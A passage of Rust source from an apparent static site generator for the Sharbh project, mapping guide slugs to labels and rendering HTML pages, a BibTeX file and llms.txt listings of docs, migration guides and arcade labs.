    ("/roam/", "Pi Roam Parity"),
    ("/migrate/opencode/", "Migrate from OpenCode"),
    ("/migrate/t3code/", "Migrate from T3 Code"),
    ("/migrate/roam/", "Migrate from Pi Roam"),
    ("/migrate/zed/", "Migrate from Zed"),
    ("/migrate/sublime/", "Migrate from Sublime"),
    ("/migrate/logseq/", "Migrate from Logseq"),
    ("/migrate/orca/", "Migrate from ORCA"),
    ("/migrate/vscode/", "Migrate from VS Code"),
    ("/migrate/antigravity/", "Migrate from Antigravity"),
    ("/enterprise/", "Enterprise Security"),
];

fn render_parity_hub_buttons(resolver: &UrlResolver, extra: &[(&str, &str)]) -> String {
    let mut out = String::new();
    for &(route, label) in PARITY_HUB_LINKS.iter().chain(extra.iter()) {
        out.push_str(&format!(
            "<a class=\"btn\" href=\"{}\">{label}</a>",
            html_escape(&resolver.href(route)),
        ));
    }
    out
}

pub(crate) fn guide_eyebrow(slug: &str) -> Option<&'static str> {
    match slug {
        "sharbh" => Some("Guide &middot; Concept Brief"),
        "mandrh" => Some("Guide &middot; Agentic OS Substrate"),
        "vyuha" => Some("Guide &middot; Sharbh Vyuha"),
        "convergence" => Some("Guide &middot; Convergence Architecture"),
        "optics" => Some("Guide &middot; Flagship Cinema Optics"),
        "attention" => Some("Guide &middot; Attention &amp; Speculation"),
        "speculate" => Some("Guide &middot; Speculative Drafts"),
        "checkers" => Some("Guide &middot; Wasm Checkers"),
        "autodetect" => Some("Guide &middot; Host Auto-Discovery"),
        "canvas" => Some("Guide &middot; Minimal Canvas"),
        "critique" => Some("Guide &middot; Auto-Discovery Review"),
        "grounding" => Some("Guide &middot; Grounding &amp; Presentations"),
        "orca" => Some("Guide &middot; Orca Surface Parity"),
        "havo" => Some("Guide &middot; Self-Improving ADE &amp; HAVO"),
        "envelopes" => Some("Guide &middot; Delegated Policy Envelopes"),
        "audit" => Some("Guide &middot; Rewrite Audit Report"),
        "evolution" => Some("Guide &middot; RFC-H3 Evolution"),
        "graphics" => Some("Guide &middot; Graphics Policy"),
        "graphics-review" => Some("Guide &middot; Graphics Review Report"),
        "rewrite" => Some("Guide &middot; Clean-Room Rewrite Boundary"),
        "recast" => Some("Guide &middot; Clean-Room Recast Gate"),
        "apps" => Some("Guide &middot; Headless App Engine"),
        "html" => Some("Guide &middot; First-Party HTML Engine"),
        "verdict" => Some("Guide &middot; App Engine Review Report"),
        "storage" => Some("Guide &middot; Disk-Bounded Workflow"),
        "contracts" => Some("Guide &middot; Cross-Repo Contracts"),
        "repro" => Some("Guide &middot; Causal Incident Reproducers"),
        "twin" => Some("Guide &middot; Runtime Twins"),
        "multica" => Some("Guide &middot; Solo Task Parity"),
        "ingress" => Some("Guide &middot; Edge Ingress &amp; Automation"),
        "switchblade" => Some("Guide &middot; Deep-Link &amp; Palette Summon"),
        "editorial" => Some("Guide &middot; Editorial Redesign"),
        "branding" => Some("Guide &middot; Brand Identity"),
        "bootstrap" => Some("Guide &middot; Bootstrap &amp; Recovery"),
        "games" => Some("Guide &middot; Games Rationalization"),
        "updater" => Some("Guide &middot; Release Signatures &amp; Rollback"),
        "font" => Some("Guide &middot; Nerd Font Suite"),
        "minimal" => Some("Guide &middot; Minimalistic Interface"),
        "reality" => Some("Guide &middot; Reality-to-Proof ADE"),
        "toolkit" => Some("Guide &middot; Toolkit &amp; Golden Vectors"),
        "protocols" => Some("Guide &middot; Protocols"),
        "bots" => Some("Guide &middot; Persistent Teammates"),
        "frontier" => Some("Guide &middot; Frontier Architecture"),
        "browser" => Some("Guide &middot; Browser Takeover"),
        "hardening" => Some("Guide &middot; Security Hardening"),
        "spaces" => Some("Guide &middot; Team Spaces"),
        "labs" => Some("Guide &middot; SharbhLabs Boundary"),
        "assurance" => Some("Guide &middot; Preventive Assurance"),
        "linkedin" => Some("Guide &middot; LinkedIn Presence"),
        "gtm" => Some("Guide &middot; GTM Strategy"),
        "business" => Some("Guide &middot; Business Model"),
        "shop" => Some("Guide &middot; Community Shop"),
        "enterprise" => Some("Guide &middot; Enterprise Architecture"),
        "identity" => Some("Guide &middot; Identity &amp; Sync"),
        "benchmarks" => Some("Guide &middot; 4D ADE Benchmark"),
        "platforms" => Some("Guide &middot; Dedicated Platforms"),
        "marketplace" => Some("Guide &middot; Marketplace"),
        "plugins" => Some("Guide &middot; Plugin Ecosystem"),
        "ptc" => Some("Guide &middot; Code Mode (PTC)"),
        "codemode" => Some("Guide &middot; Code Mode v0.2.0"),
        "blobs" => Some("Guide &middot; Verified Blobs"),
        "inference" => Some("Guide &middot; Local Inference"),
        "quota" => Some("Guide &middot; Quota &amp; Rotation"),
        "venture" => Some("Guide &middot; Venture Readiness"),
        "sovereignty" => Some("Guide &middot; Sovereignty"),
        "airgap" => Some("Guide &middot; Air-Gap Bundles"),
        "proximity" => Some("Guide &middot; Proximity Mesh"),
        "swarm" => Some("Guide &middot; Swarm Lifecycle"),
        "settings" => Some("Guide &middot; Settings Matrix"),
        "journeys" => Some("Guide &middot; Dev Journeys"),
        "portal" => Some("Guide &middot; Web Platform"),
        "pillars" => Some("Guide &middot; Public Pillars"),
        "onboarding" => Some("Guide &middot; Contributor Onboarding"),
        "reference" => Some("Guide &middot; Source-Verified Reference"),
        "arcade" => Some("Guide &middot; Developer Arcade"),
        "flagship" => Some("Guide &middot; Flagship Arcade"),
        "icons" => Some("Guide &middot; Icon System"),
        "workbench" => Some("Guide &middot; Desktop Workbench"),
        "shell" => Some("Guide &middot; Minimal 2-Zone Shell"),
        "diligence" => Some("Guide &middot; Diligence Brief"),
        "proof" => Some("Guide &middot; Containment Proof"),
        "faq" => Some("Guide &middot; Enterprise FAQ"),
        "pilot" => Some("Guide &middot; Pilot Kit"),
        "mesh" => Some("Guide &middot; Compute Mesh"),
        "narrative" => Some("Guide &middot; Narrative Playbook"),
        "pitch" => Some("Guide &middot; Pitch Deck"),
        "sublime" => Some("Guide &middot; Sublime Parity"),
        "outliner" => Some("Guide &middot; Logseq Outliner"),
        "morph" => Some("Guide &middot; Morphing UI"),
        "voice" => Some("Guide &middot; Verbal Identity"),
        "t3code" => Some("Guide &middot; T3 Code Parity"),
        "roam" => Some("Guide &middot; Pi Roam Parity"),
        "zed" => Some("Guide &middot; Zed &amp; Delta Parity"),
        "opencode" => Some("Guide &middot; OpenCode Surfaces"),
        "review" => Some("Guide &middot; Proof-Carrying Review"),
        "websites" => Some("Guide &middot; Five-Website Polish"),
        "catalog" => Some("Guide &middot; Five-Site Audit &amp; Apps Catalog"),
        "antigravity" => Some("Guide &middot; Antigravity Workbench"),
        "showcase" => Some("Guide &middot; Live Showcase"),
        "replay" => Some("Guide &middot; Receipt Replay RFC"),
        "demo" => Some("Guide &middot; Demo Funnel RFC"),
        "testing" => Some("Guide &middot; Tantrh TDD"),
        "reliability" => Some("Guide &middot; UI Reliability"),
        "architecture" => Some("Guide &middot; Master Architecture"),
        "rings" => Some("Guide &middot; Five-Layer Rings"),
        "renderer" => Some("Guide &middot; GUI Renderer"),
        "workflows" => Some("Guide &middot; Parallel Workflows"),
        "fix" => Some("Guide &middot; Fix Pipeline"),
        "roadmap" => Some("Guide &middot; Release Roadmap"),
        "brand" => Some("Guide &middot; Brand Spec"),
        "manikya" => Some("Guide &middot; Manikya Brand Identity"),
        "design-system" => Some("Guide &middot; Visual Design System"),
        "iconography" => Some("Guide &middot; Brand Iconography"),
        "voice-kit" => Some("Guide &middot; Verbal Identity Kit"),
        "fonts" => Some("Guide &middot; Nerd Font Guide"),
        "font-suite" => Some("Guide &middot; Font Suite Spec"),
        "landscape" => Some("Guide &middot; Landscape Matrix"),
        "view" => Some("Guide &middot; Universal View"),
        "principles" => Some("Guide &middot; Principles Record"),
        "gui" => Some("Guide &middot; GUI Pointer"),
        "shulini" => Some("Guide &middot; Two-Track Pointer"),
        "agents" => Some("Guide &middot; Workspace Rules"),
        _ => None,
    }
}

fn humanize_slug(slug: &str) -> String {
    slug.split(['-', '_'])
        .filter(|w| !w.is_empty())
        .map(|w| {
            let mut chars = w.chars();
            match chars.next() {
                Some(c) => format!("{}{}", c.to_ascii_uppercase(), chars.as_str()),
                None => String::new(),
            }
        })
        .collect::<Vec<_>>()
        .join(" ")
}

fn render_journeys_page(data: &SiteData, p: &DocPrefix, resolver: &UrlResolver) -> String {
    let total_screens: usize = data
        .journeys
        .surfaces
        .iter()
        .map(|s| s.screen_titles.len())
        .sum();
    let flow_count = data.journeys.flow_slugs.len();
    let surface_count = data.journeys.surfaces.len();
    let mut flow_chips = String::new();
    for slug in &data.journeys.flow_slugs {
        flow_chips.push_str(&format!(
            "<span class=\"status-pill status-pill--info\"><code>{}</code></span> ",
            html_escape(slug)
        ));
    }
    let mut cards = String::new();
    for s in &data.journeys.surfaces {
        let title = humanize_slug(&s.id);
        let svg_html = if let Some(ref file) = s.svg_filename {
            let url = html_escape(&resolver.asset(&format!("journeys/{file}")));
            format!(
                "<figure class=\"gallery-card\"><div class=\"carousel-media journey-media\"><img src=\"{url}\" alt=\"{} wireframe atlas\" width=\"{}\" height=\"{}\" loading=\"lazy\"></div><figcaption class=\"gallery-label\"><span>{} <code class=\"muted\">{}&times;{} SVG</code></span><a class=\"carousel-btn\" href=\"{url}\">{file}</a></figcaption></figure>",
                html_escape(&title),
                s.canvas_width,
                s.canvas_height,
                html_escape(&title),
                s.canvas_width,
                s.canvas_height,
                file = html_escape(file),
            )
        } else {
            String::new()
        };
        let mut screen_list = String::new();
        for scr in &s.screen_titles {
            screen_list.push_str(&format!("<li>{}</li>", html_escape(scr)));
        }
        cards.push_str(&format!(
            "<article class=\"card\"><div class=\"eyebrow\">{} &middot; {} SCREENS</div><h3>{}</h3>{svg_html}<ul>{screen_list}</ul></article>\n",
            html_escape(&s.id.to_ascii_uppercase()),
            s.screen_titles.len(),
            html_escape(&title),
        ));
    }
    format!(
        "<p class=\"breadcrumb\"><a href=\"{}\">Home</a> / Journeys</p>\n\
<div class=\"eyebrow\">{} EXECUTABLE WIREFRAMES &amp; FLOWS</div>\n\
<h1>Developer Journeys &amp; Six-Surface Wireframes</h1>\n\
<p class=\"lead\">Generated straight from <code>journeys/flows/*.yaml</code>, <code>journeys/generated/contracts.json</code>, and <code>journeys/generated/svg/*.svg</code> with zero JavaScript.</p>\n\
<div class=\"btn-row\"><a class=\"btn btn-primary\" href=\"{}\">Journeys Synthesis Guide {}</a><a class=\"btn\" href=\"{}\">Surfaces Spec {}</a></div>\n\
<section class=\"telemetry-rail\"><div class=\"rail-grid rail-grid--4\">\
<div class=\"rail-cell\"><span class=\"rail-num\">{flow_count}</span><span class=\"rail-lbl\">Flow Specs</span></div>\
<div class=\"rail-cell\"><span class=\"rail-num\">{surface_count}</span><span class=\"rail-lbl\">Wireframe Surfaces</span></div>\
<div class=\"rail-cell\"><span class=\"rail-num\">{total_screens}</span><span class=\"rail-lbl\">Contract Screens</span></div>\
<div class=\"rail-cell\"><span class=\"rail-num\">0 B</span><span class=\"rail-lbl\">Client JS</span></div>\
</div></section>\n\
<h2>Executable Flow Specifications</h2>\n\
<p class=\"prose\">{flow_chips}</p>\n\
<h2>Surface Wireframe Atlases</h2>\n\
<div class=\"grid grid-2\">\n{cards}</div>\n",
        html_escape(&resolver.href("/")),
        icon("layout"),
        html_escape(&resolver.href(&format!("{}/journeys/", p.guides))),
        icon("arrow-right"),
        html_escape(&resolver.href(&format!("{}/surfaces/", p.specs))),
        icon("arrow-right"),
    )
}

fn render_doc_index_table(
    target: SiteTarget,
    title: &str,
    lead: &str,
    docs: &[DocPage],
    base: &str,
    resolver: &UrlResolver,
) -> String {
    let mut s = format!(
        "<p class=\"breadcrumb\"><a href=\"{}\">Home</a> / <a href=\"{}\">Docs</a> / {}</p>\n\
<h1>{} ({})</h1>\n<p class=\"lead\">{}</p>\n\
<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>Document</th><th>Summary</th><th>Source</th></tr></thead><tbody>\n",
        resolver.href("/"),
        resolver.href("/docs/"),
        html_escape(title),
        html_escape(title),
        docs.len(),
        html_escape(lead)
    );
    for d in docs {
        s.push_str(&format!(
            "<tr><td><a href=\"{}\"><strong>{}</strong></a><br><code class=\"muted\">{}</code></td><td>{}</td><td class=\"nowrap\"><a href=\"https://github.com/Tantrh/sharbh/blob/main/{}\">GitHub</a></td></tr>\n",
            resolver.href(&doc_route(target, base, d)),
            html_escape(&d.title),
            html_escape(&d.slug),
            html_escape(&d.summary),
            html_escape(&d.rel_path)
        ));
    }
    s.push_str("</tbody></table></div>\n");
    s
}

fn render_research_index(data: &SiteData, p: &DocPrefix, resolver: &UrlResolver) -> String {
    let bib_route = format!("{}/references.bib", p.research);
    let mut res_body = format!(
        "<p class=\"breadcrumb\"><a href=\"{}\">Home</a> / <a href=\"{}\">Docs</a> / Research</p>\n\
<h1>Verified Research Catalog ({} Papers, {} Domain Briefs)</h1>\n\
<p class=\"lead\">Read full domain briefs in-site below, download <a href=\"{}\"><code>references.bib</code></a>, or filter verified papers with pure CSS.</p>\n\
<div class=\"grid grid-3 spotlight-grid\">\n",
        resolver.href("/"),
        resolver.href("/docs/"),
        data.catalog.papers.len(),
        data.research_briefs.len(),
        resolver.href(&bib_route)
    );
    for b in &data.research_briefs {
        res_body.push_str(&format!(
            "<a class=\"card-link\" href=\"{}\"><div><div class=\"eyebrow\">DOMAIN BRIEF</div><h3>{}</h3><p class=\"muted\">{}</p></div><span class=\"card-foot\">Read Brief {}</span></a>\n",
            resolver.href(&format!("{}/{}/", p.research, b.slug)),
            html_escape(&b.title),
            html_escape(&b.summary),
            icon("arrow-right")
        ));
    }
    res_body.push_str("</div>\n<h2>Verified Paper Catalog</h2>\n<input class=\"filter-input\" type=\"radio\" name=\"d\" id=\"d-all\" checked>");
    for dom in &data.catalog.domains {
        res_body.push_str(&format!(
            "<input class=\"filter-input\" type=\"radio\" name=\"d\" id=\"d-{}\">",
            html_escape(&dom.slug)
        ));
    }
    res_body.push_str(
        "<div class=\"filter-bar\"><label class=\"filter-pill\" for=\"d-all\">All</label>",
    );
    for dom in &data.catalog.domains {
        res_body.push_str(&format!(
            "<label class=\"filter-pill\" for=\"d-{}\">{}</label>",
            html_escape(&dom.slug),
            html_escape(&dom.slug)
        ));
    }
    res_body.push_str("</div>\n<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>Title</th><th>Domain</th><th>Tier</th><th>Published</th><th>Link</th></tr></thead><tbody>\n");
    for paper in &data.catalog.papers {
        res_body.push_str(&format!(
            "<tr data-d=\"{}\"><td>{}</td><td><code>{}</code></td><td>{}</td><td class=\"nowrap\">{}</td><td><a href=\"{}\" rel=\"noopener noreferrer\" target=\"_blank\">Source</a></td></tr>\n",
            html_escape(&paper.domain),
            html_escape(&paper.title),
            html_escape(&paper.domain),
            html_escape(paper.trust_tier.as_str()),
            html_escape(&paper.published),
            html_escape(&sanitize_external_url(&paper.abs_url))
        ));
    }
    res_body.push_str("</tbody></table></div>\n");
    res_body
}

fn build_references_bib(data: &SiteData) -> String {
    if data.catalog.papers.is_empty() {
        return String::new();
    }
    let mut bib = String::new();
    for paper in &data.catalog.papers {
        bib.push_str(&format!(
            "@misc{{{},\n  title = {{{}}},\n  year = {{{}}},\n  url = {{{}}}\n}}\n\n",
            paper.bibtex_key(),
            paper.title,
            paper.published.chars().take(4).collect::<String>(),
            paper.abs_url
        ));
    }
    bib
}

fn build_llms_txt(data: &SiteData, p: &DocPrefix, resolver: &UrlResolver) -> String {
    let tagline = data
        .facts
        .narrative
        .as_ref()
        .and_then(|r| r.as_ref().ok())
        .map(|n| n.positioning.tagline.as_str())
        .unwrap_or("Local-first pure-Rust runtime that isolates code agents with OS sandboxes, Cedar policies, scoped credential proxies, and instant /undo rollback.");
    let mut llms = format!("# Sharbh\n\n> {tagline} Version: {}.\n", data.facts.version);
    if let Some(Ok(cat)) = data.facts.features_catalog.as_ref() {
        use srx_docgen::features::CapabilityMaturity;
        let built = cat
            .capabilities
            .iter()
            .filter(|c| c.maturity == CapabilityMaturity::BuiltToday)
            .count();
        llms.push_str(&format!(
            "\n## Product Capabilities\n- [All Sharbh Features]({}) — {} capabilities across {} domains ({built} built today in source)\n",
            resolver.canonical("/features/"),
            cat.capabilities.len(),
            cat.domains.len()
        ));
        for d in &cat.domains {
            llms.push_str(&format!("- **{}**: {}\n", d.title, d.summary));
        }
    }
    llms.push_str("\n## Core Principles\n");
    for d in &data.principles_docs {
        llms.push_str(&format!(
            "- [{}]({})\n",
            d.title,
            resolver.canonical(&format!("{}/{}/", p.principles, d.slug))
        ));
    }
    llms.push_str("\n## Normative Specs\n");
    for d in &data.specs_docs {
        llms.push_str(&format!(
            "- [{}]({})\n",
            d.title,
            resolver.canonical(&format!("{}/{}/", p.specs, d.slug))
        ));
    }
    llms.push_str("\n## ADRs\n");
    for d in &data.adr_docs {
        llms.push_str(&format!(
            "- [{}]({})\n",
            d.title,
            resolver.canonical(&format!("{}/{}/", p.adr, d.slug))
        ));
    }
    llms.push_str("\n## Product Pages\n");
    for (route, label) in [
        ("/journeys/", "Six-Surface Journeys & Wireframe Atlases"),
        ("/learn/katas/", "Sharbh Onboarding Katas"),
        (
            "/reference/",
            "Source-Verified Reference (CLI, Crates, Diagnostics, Environment)",
        ),
        (
            "/learn/cookbook-wrap/",
            "Cookbook: Check Health and Wrap Commands",
        ),
        (
            "/learn/cookbook-policy/",
            "Cookbook: Audit Policy and Verify Katas",
        ),
        (
            "/learn/cookbook-verify/",
            "Cookbook: Verify Docs, Citations, and Flagship Budgets",
        ),
        (
            "/learn/cookbook-site/",
            "Cookbook: Build and Verify the Static Portal",
        ),
        (
            "/learn/cookbook-pr/",
            "Cookbook: Ship Your First Signed PR in 15 Minutes",
        ),
        ("/learn/troubleshooting/", "Sharbh Troubleshooting Guide"),
        ("/models/", "42-Provider Model Catalog"),
        ("/workflows/", "Multi-Surface Workflows"),
        ("/showcase/", "Morph Fidelity Showcase"),
        ("/learn/studio/", "Developer Proof Studio (4-Tab Rust-WASM)"),
        ("/config/", "Settings & DX Reference"),
        ("/migrate/opencode/", "OpenCode Migration Guide"),
        ("/t3code/", "T3 Code Full-Surface Parity"),
        ("/migrate/t3code/", "T3 Code Migration Guide"),
        ("/roam/", "Pi Roam Full-Surface Parity"),
        ("/migrate/roam/", "Pi Roam Migration Guide"),
        ("/zed/", "Zed & Zed Delta Parity"),
        ("/migrate/zed/", "Zed & Zed Delta Migration Guide"),
        ("/migrate/orca/", "ORCA Migration Guide"),
        ("/migrate/vscode/", "VS Code & RSCode Migration Guide"),
        ("/migrate/sublime/", "Sublime Text Migration Guide"),
        ("/migrate/logseq/", "Logseq Migration Guide"),
        ("/editor/", "Native Editor Parity"),
        ("/outliner/", "Native Outliner & Logseq Parity"),
        ("/ide/", "Native IDE & RSCode Parity"),
        ("/antigravity/", "Antigravity Full-Surface Parity"),
        ("/migrate/antigravity/", "Antigravity Migration Guide"),
        (
            "/customizations/",
            "Customizations, Rules, Skills, Hooks & MCP",
        ),
        ("/enterprise/", "Enterprise Security & Policy"),
    ] {
        llms.push_str(&format!("- [{label}]({})\n", resolver.canonical(route)));
    }
    llms.push_str("\n## Interactive Labs & Arcade\n");
    for (route, label) in [
        (
            "/learn/play/metro/",
            "Metro Rail — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/vault/",
            "Obsidian Vault — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/breaker/",
            "Vault Breaker — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/bastion/",
            "Cyber Bastion — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/pinball/",
            "Cyber Pinball — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/drift/",
            "Cyber Drift — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/vanguard/",
            "Cyber Vanguard — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/green/",
            "Cyber Green — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/billiards/",
            "Cyber Cue — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/bowling/",
            "Cyber Bowl — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/hockey/",
            "Cyber Rink — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/stack/",
            "Cyber Stack — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/maze/",
            "Cyber Maze — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/cycle/",
            "Cyber Cycle — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/roll/",
            "Cyber Roll — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/cross/",
            "Cyber Cross — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/tank/",
            "Cyber Tank — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/hop/",
            "Cyber Hop — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/invade/",
            "Cyber Invade — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/bomber/",
            "Cyber Bomber — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/meteor/",
            "Cyber Meteor — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/missile/",
            "Cyber Missile — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/lander/",
            "Cyber Lander — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/viper/",
            "Cyber Viper — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/vortex/",
            "Cyber Vortex — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/dig/",
            "Cyber Dig — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/defend/",
            "Cyber Defend — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/joust/",
            "Cyber Joust — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/climb/",
            "Cyber Climb — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/blitz/",
            "Cyber Blitz — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/slice/",
            "Cyber Slice — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/burst/",
            "Cyber Burst — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/dash/",
            "Cyber Dash — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/slide/",
            "Cyber Slide — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/vial/",
            "Cyber Vial — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/raid/",
            "Cyber Raid — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/lode/",
            "Cyber Lode — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/rover/",
            "Cyber Rover — 3D Containment Lab (WebGL2 PBR)",
        ),
        (
            "/learn/play/heli/",
            "Cyber Heli — Quarantine Rescue Trainer (WebGL2 PBR)",
        ),
        (
            "/learn/play/lift/",
            "Cyber Lift — Compartment Floor Lift Trainer (WebGL2 PBR)",
        ),
        (
            "/learn/play/dive/",
            "Cyber Dive — Abyss Oxygen Airlock Trainer (WebGL2 PBR)",
        ),
        (
            "/learn/play/dome/",
            "Cyber Dome — Orbital Shield Ring Trainer (WebGL2 PBR)",
        ),
        (
            "/learn/play/fort/",
            "Cyber Fort — Fortress Altitude Gate Trainer (WebGL2 PBR)",
        ),
        (
            "/learn/play/disc/",
            "Cyber Disc — Arena Boundary Reflection Trainer (WebGL2 PBR)",
        ),
        (
            "/learn/play/chef/",
            "Cyber Chef — Slab Cascade Kitchen Trainer (WebGL2 PBR)",
        ),
        (
            "/learn/play/serve/",
            "Cyber Serve — Counter Lane Arcade Trainer (WebGL2 PBR)",
        ),
        (
            "/learn/play/rally/",
            "Cyber Rally — Maze Chase Fuel Guard Trainer (WebGL2 PBR)",
        ),
        (
            "/learn/play/pipe/",
            "Cyber Pipe — Conduit Port Router Trainer (WebGL2 PBR)",
        ),
        (
            "/learn/play/sweep/",
            "Cyber Sweep — Hazard Grid Neighbor Guard Trainer (WebGL2 PBR)",
        ),
        (
            "/learn/play/push/",
            "Cyber Push — Warehouse Crate Push Guard Trainer (WebGL2 PBR)",
        ),
        (
            "/learn/play/flip/",
            "Cyber Flip — Relay Matrix Parity Flip Trainer (WebGL2 PBR)",
        ),
        (
            "/learn/play/lock/",
            "Cyber Lock — Coupled Tumbler Ring Lock Trainer (WebGL2 PBR)",
        ),
        (
            "/learn/play/beam/",
            "Cyber Beam — Optical Mirror Beam Router Trainer (WebGL2 PBR)",
        ),
        (
            "/learn/play/sort/",
            "Cyber Sort — Tower of Hanoi Disk Sort Trainer (WebGL2 PBR)",
        ),
        (
            "/learn/play/peg/",
            "Cyber Peg — Bitmask Peg Solitaire Trainer (WebGL2 PBR)",
        ),
        (
            "/learn/play/pair/",
            "Cyber Pair — Memory Pair-Match Matrix Trainer (WebGL2 PBR)",
        ),
    ] {
        llms.push_str(&format!("- [{label}]({})\n", resolver.canonical(route)));
    }
    if is_pre_ga(data) {
        llms.push_str(
            "\n## Tantrh Websites\n\
- [Sharbh (sharbh.dev)](https://sharbh.dev/)\n\
- [Tantrh Company Hub](https://tantrh.com/llms.txt)\n\
- [Sharbh Hub (hub.sharbh.dev)](https://hub.sharbh.dev/)\n\
- [Sharbh Marketplace (market.sharbh.dev)](https://market.sharbh.dev/)\n\
- [Shulni (shulni.dev)](https://shulni.dev/)\n\
- [Shulni Hub (hub.shulni.dev)](https://hub.shulni.dev/)\n\
- [Shulni Marketplace (market.shulni.dev)](https://market.shulni.dev/)\n\
- [Prangri (prangri.dev)](https://prangri.dev/)\n\
- [Prangri Hub (hub.prangri.dev)](https://hub.prangri.dev/)\n\
- [Prangri Marketplace (market.prangri.dev)](https://market.prangri.dev/)\n\
- [Mandrh (mandrh.dev)](https://mandrh.dev/) — Capability-isolated Agentic OS substrate (`mn`, Apache-2.0, 0 B JS/WASM).\n",
        );
    } else {
        llms.push_str(
            "\n## Tantrh Websites\n\
- [Sharbh (sharbh.dev)](https://sharbh.dev/)\n\
- [Tantrh Company Hub](https://tantrh.com/llms.txt)\n\
- [Sharbh Hub (hub.sharbh.dev)](https://hub.sharbh.dev/)\n\
- [Sharbh Marketplace (market.sharbh.dev)](https://market.sharbh.dev/)\n\
- [Sharbh App (app.sharbh.dev)](https://app.sharbh.dev/)\n\
- [Shulni (shulni.dev)](https://shulni.dev/)\n\
- [Shulni Hub (hub.shulni.dev)](https://hub.shulni.dev/)\n\
- [Shulni Marketplace (market.shulni.dev)](https://market.shulni.dev/)\n\
- [Shulni App (app.shulni.dev)](https://app.shulni.dev/)\n\
- [Prangri (prangri.dev)](https://prangri.dev/)\n\
- [Prangri Hub (hub.prangri.dev)](https://hub.prangri.dev/)\n\
- [Prangri Marketplace (market.prangri.dev)](https://market.prangri.dev/)\n\
- [Prangri App (app.prangri.dev)](https://app.prangri.dev/)\n\
- [Mandrh (mandrh.dev)](https://mandrh.dev/)\n",
        );
    }
    llms
}

fn build_llms_full_txt(data: &SiteData) -> String {
    let mut llms_full = format!(
        "# Sharbh Normative Corpus (v{})\n\n> Normative guides, crate specs, ADRs, feature specs, and persona handbooks. Excludes competitor dossiers.\n",
        data.facts.version
    );
    let groups: &[&[DocPage]] = &[
        &data.guide_docs,
        &data.principles_docs,
        &data.specs_docs,
        &data.adr_docs,
        &data.feature_docs,
    ];
    for docs in groups {
        for d in *docs {
            if d.rel_path == "features/unified.md" {
                continue;
            }
            llms_full.push_str(&format!(
                "\n---\n\n<!-- source: {} -->\n{}\n",
                d.rel_path,
                strip_front_matter(&d.body_md).trim()
            ));
        }
    }
    for d in data.learn_handbooks.values() {
        llms_full.push_str(&format!(
            "\n---\n\n<!-- source: {} -->\n{}\n",
            d.rel_path,
            strip_front_matter(&d.body_md).trim()
        ));
    }
    llms_full
}

fn emit_showcase_route(
    ctx: &ShellCtx<'_>,
    data: &SiteData,
    p: &DocPrefix,
    pages: &mut BTreeMap<String, String>,
) {
    let morph_doc_href = ctx.resolver.href(&format!("{}/morph/", p.guides));
    let adr_slug = data
        .adr_docs
        .iter()
        .find(|d| d.rel_path == "adr/0021-morph.md")
        .map_or("0021-morph", |d| d.slug.as_str());
    let adr_href = ctx.resolver.href(&format!("{}/{adr_slug}/", p.adr));
    let surfaces_href = ctx.resolver.href(&format!("{}/surfaces/", p.specs));
    let contain_href = ctx.resolver.href("/contain/");
    let replay_route_href =
        if ctx.target == SiteTarget::Website && ctx.resolver.replay_sri.is_some() {
            Some(ctx.resolver.href("/contain/replay/"))
        } else {
            None
        };
    let studio_route_href = if ctx.target == SiteTarget::Website {
        Some(ctx.resolver.href("/learn/studio/"))
    } else {
        None
    };
    let play_href = match ctx.target {
        SiteTarget::Website => ctx.resolver.href("/learn/play/"),
        SiteTarget::GhPages => ctx.resolver.href("/games/"),
    };
    let body = crate::showcase::render_showcase_page(
        ctx.resolver,
        &morph_doc_href,
        &adr_href,
        &surfaces_href,
        &contain_href,
        replay_route_href.as_deref(),
        studio_route_href.as_deref(),
        &play_href,
    );
    pages.insert(
        "/showcase/".to_owned(),
        page_shell(
            ctx,
            "/showcase/",
            "Morph Fidelity Showcase",
            "Interactive zero-JS showcase of Sharbh F0-F5 adaptive fidelity, Three-Zone Optical Graph, and uncapped VRR pacing.",
            &body,
        ),
    );
}

fn emit_contain_routes(
    ctx: &ShellCtx<'_>,
